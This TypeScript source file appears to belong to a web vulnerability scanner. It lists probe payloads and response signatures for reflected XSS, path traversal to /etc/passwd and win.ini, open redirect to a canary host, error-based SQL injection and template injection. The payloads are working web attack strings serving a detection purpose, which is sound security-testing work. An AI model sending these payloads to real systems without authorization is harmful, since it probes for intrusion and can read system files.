/**
 * Active "confirmation" probe payloads + response signatures.
 *
 * These are SENT over the network, one payload per request, by the active
 * engine to confirm a vulnerability (reflect a unique marker, read a known
 * file, trigger a DB error, evaluate a template, bounce to our canary host).
 * They are curated and bounded to the highest-signal entries on purpose:
 * each set is small so probing stays quiet and every entry yields an
 * unambiguous, low-false-positive signal in the RESPONSE.
 *
 * Engine substitutes these literal tokens at send time:
 *   __RMG__  -> a unique random marker (so a reflection is provably OURS)
 *   __OOB__  -> our open-redirect canary host (rummage-oob.invalid)
 *
 * Sources (both MIT licensed):
 *   - PayloadsAllTheThings  https://github.com/swisskyrepo/PayloadsAllTheThings
 *       (MIT License, Copyright (c) 2019 Swissky) — XSS, Directory Traversal,
 *       Open Redirect, SQL Injection, Server Side Template Injection.
 *   - SecLists               https://github.com/danielmiessler/SecLists
 *       (MIT License) — Fuzzing/LFI (LFI-Jhaddix.txt),
 *       Fuzzing/Databases, Discovery/Web-Content redirect param lists.
 *
 * Payload STRINGS below are public, widely-published test strings, not secrets.
 */

/**
 * Reflected-XSS canaries. Each contains __RMG__ so the engine can confirm the
 * exact payload reflected UNENCODED (the marker makes every hit provably ours).
 * Covers HTML body, attribute-breakout (double & single quote), script / JS
 * string context, and raw-text element (title/textarea/script) breakouts.
 */
export const XSS_PAYLOADS: readonly string[] = [
  // HTML element context
  "<svg onload=alert(__RMG__)>",
  "<svg/onload=alert(__RMG__)>",
  "<img src=x onerror=alert(__RMG__)>",
  "<details open ontoggle=alert(__RMG__)>",
  "<input autofocus onfocus=alert(__RMG__)>",
  "<body onload=alert(__RMG__)>",
  "<marquee onstart=alert(__RMG__)>",
  "<video><source onerror=alert(__RMG__)>",
  // Quoted-attribute breakout
  '"><svg onload=alert(__RMG__)>',
  "'><svg onload=alert(__RMG__)>",
  '"><img src=x onerror=alert(__RMG__)>',
  "'><img src=x onerror=alert(__RMG__)>",
  '"><script>alert(__RMG__)</script>',
  "'><script>alert(__RMG__)</script>",
  '"><input autofocus onfocus=alert(__RMG__)>',
  // Unquoted-attribute / event breakout
  '" autofocus onfocus=alert(__RMG__) x="',
  "' autofocus onfocus=alert(__RMG__) x='",
  '" onmouseover=alert(__RMG__) x="',
  // JavaScript string context
  "';alert(__RMG__)//",
  '";alert(__RMG__)//',
  "`-alert(__RMG__)-`",
  "</script><script>alert(__RMG__)</script>",
  "</script><svg onload=alert(__RMG__)>",
  // Raw-text element breakout
  "</title><svg onload=alert(__RMG__)>",
  "</textarea><svg onload=alert(__RMG__)>",
  // URI context (href/src)
  "javascript:alert(__RMG__)",
] as const;

/**
 * Path traversal, aimed at /etc/passwd (Unix) and win.ini / boot.ini (Windows):
 * plain, URL-encoded, double-URL-encoded, overlong-UTF-8, %u Unicode, the
 * ....// and ..;/ filter bypasses, trailing NULL, and Windows backslash forms.
 */
export const TRAVERSAL_PAYLOADS: readonly string[] = [
  "../../../../../../../../etc/passwd",
  "/../../../../../../../../etc/passwd",
  "../../../../../../../../etc/passwd%00",
  "....//....//....//....//....//etc/passwd",
  "..%2f..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
  "%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
  "..%252f..%252f..%252f..%252f..%252fetc%252fpasswd",
  "%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd",
  "..%c0%af..%c0%af..%c0%af..%c0%afetc%c0%afpasswd",
  "%c0%ae%c0%ae%c0%af%c0%ae%c0%ae%c0%afetc%c0%afpasswd",
  "..%u2215..%u2215..%u2215..%u2215etc%u2215passwd",
  "..;/..;/..;/..;/..;/etc/passwd",
  "/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd",
  "file:///etc/passwd",
  "/etc/passwd",
  // Windows
  "..\\..\\..\\..\\..\\..\\..\\..\\windows\\win.ini",
  "....\\\\....\\\\....\\\\....\\\\windows\\win.ini",
  "..%5c..%5c..%5c..%5c..%5c..%5cwindows%5cwin.ini",
  "..%255c..%255c..%255c..%255cwindows%255cwin.ini",
  "%2e%2e%5c%2e%2e%5c%2e%2e%5cwindows%5cwin.ini",
  "C:\\windows\\win.ini",
  "C:\\boot.ini",
  "\\..\\..\\..\\..\\..\\windows\\win.ini",
  "..\\..\\..\\..\\..\\..\\..\\..\\boot.ini",
] as const;

/**
 * Proof that a traversal payload actually read the target file in the body.
 * High-signal only: the /etc/passwd root line, win.ini section headers, and the
 * boot.ini loader header. These do not appear in normal responses.
 */
export const TRAVERSAL_SIGNATURES: readonly RegExp[] = [
  /root:[^:\n]*:0:0:/, // /etc/passwd root entry
  /daemon:[^:\n]*:1:1:/, // /etc/passwd daemon entry (secondary confirmation)
  // NB: a bare `[fonts]`/`[extensions]`/`[files]` section was dropped — those
  // headings appear on benign INI/config/docs pages (false positives). The two
  // specific win.ini/boot.ini lines below stay.
  /for 16-bit app support/i, // win.ini header comment
  /\[boot loader\]/i, // boot.ini
] as const;

/**
 * Open-redirect param VALUES, all pointing at our canary host __OOB__.
 * Includes scheme-relative, missing-slash, backslash, and encoded-slash forms
 * that commonly slip past naive allow-list / prefix checks.
 */
export const OPEN_REDIRECT_PAYLOADS: readonly string[] = [
  "https://__OOB__",
  "http://__OOB__",
  "https://__OOB__/",
  "//__OOB__",
  "//__OOB__/",
  "///__OOB__",
  "////__OOB__",
  "https:__OOB__",
  "https:/__OOB__",
  "/\\/__OOB__",
  "\\/\\/__OOB__",
  "/\\__OOB__",
  "/\\/\\/__OOB__",
  "https:/\\__OOB__",
  "%2f%2f__OOB__",
  "/%2f%2f__OOB__",
  "//__OOB__%2f..",
  "https://trusted@__OOB__",
  "//__OOB__%E3%80%82",
  "/\t/__OOB__",
] as const;

/**
 * Common parameter names worth injecting redirect/traversal payloads into.
 */
export const REDIRECT_PARAM_NAMES: readonly string[] = [
  "url",
  "redirect",
  "redirect_uri",
  "redirect_url",
  "redir",
  "next",
  "return",
  "return_to",
  "returnTo",
  "returnUrl",
  "return_path",
  "dest",
  "destination",
  "continue",
  "goto",
  "go",
  "target",
  "rurl",
  "view",
  "to",
  "out",
  "link",
  "callback",
  "image_url",
  "checkout_url",
  "file",
  "path",
  "page",
] as const;

/**
 * Error-based SQLi probe values: quote/paren/comment breakers that provoke a
 * DBMS syntax error when the value lands unparameterized in a query.
 */
export const SQLI_PAYLOADS: readonly string[] = [
  "'",
  '"',
  "`",
  "\\",
  "')",
  '")',
  "';",
  "'--",
  "' --",
  "'#",
  "'\"",
  "1'",
  '1"',
  "1')",
  "' OR '1'='1",
  "') OR ('1'='1",
  "'||'",
  "';WAITFOR DELAY '0:0:0'--",
  "' AND 1=1--",
  "') AND ('1'='1",
] as const;

/**
 * DB error strings that confirm error-based SQLi. Drawn from the sqlmap-style
 * DBMS error fingerprints (MySQL / PostgreSQL / MSSQL / Oracle / SQLite).
 */
export const SQL_ERROR_SIGNATURES: readonly RegExp[] = [
  // MySQL / MariaDB
  /You have an error in your SQL syntax/i,
  /check the manual that corresponds to your (?:MySQL|MariaDB) server version/i,
  /valid MySQL result/i,
  /\bWarning.*\bmysqli?_/i,
  // PostgreSQL
  /PostgreSQL.*ERROR/i,
  /unterminated quoted string at or near/i,
  /\bpg_query\(\)/i,
  /syntax error at or near/i,
  // Microsoft SQL Server
  /Unclosed quotation mark after the character string/i,
  /Incorrect syntax near/i,
  /Microsoft OLE DB Provider for SQL Server/i,
  /System\.Data\.SqlClient\.SqlException/i,
  // Oracle
  /\bORA-\d{5}\b/,
  /quoted string not properly terminated/i,
  // SQLite
  /SQLite3?::/i,
  /\bSQLITE_ERROR\b/,
  /unrecognized token:/i,
] as const;

/**
 * SSTI probes mapped to the exact rendered marker that proves evaluation.
 * Conservative, low-FP set: arithmetic tags for the major engines plus the
 * Jinja/Twig string-multiply discriminator ("7777777" is effectively unique).
 * The engine should only confirm when `expect` appears AND the raw `payload`
 * does NOT, so reflected-but-unrendered input is not mistaken for a hit.
 */
export const SSTI_PROBES: ReadonlyArray<{ payload: string; expect: string }> = [
  // High-entropy product markers (1787569 / 7777777) instead of "49": a 2-digit
  // result occurs all over real pages and false-confirms SSTI on a coincidence.
  { payload: "{{1337*1337}}", expect: "1787569" }, // Jinja2/Twig/Nunjucks (+ double-brace)
  { payload: "${1337*1337}", expect: "1787569" }, // FreeMarker, JSP EL, Groovy
  { payload: "#{1337*1337}", expect: "1787569" }, // Thymeleaf, Ruby
  { payload: "${{1337*1337}}", expect: "1787569" }, // generic polyglot double-brace
  { payload: "*{1337*1337}", expect: "1787569" }, // Thymeleaf selection expr
  { payload: "<%= 1337*1337 %>", expect: "1787569" }, // ERB, EJS
  { payload: "@(1337*1337)", expect: "1787569" }, // Razor
  { payload: "{{7*'7'}}", expect: "7777777" }, // Jinja2 string-multiply discriminator
] as const;
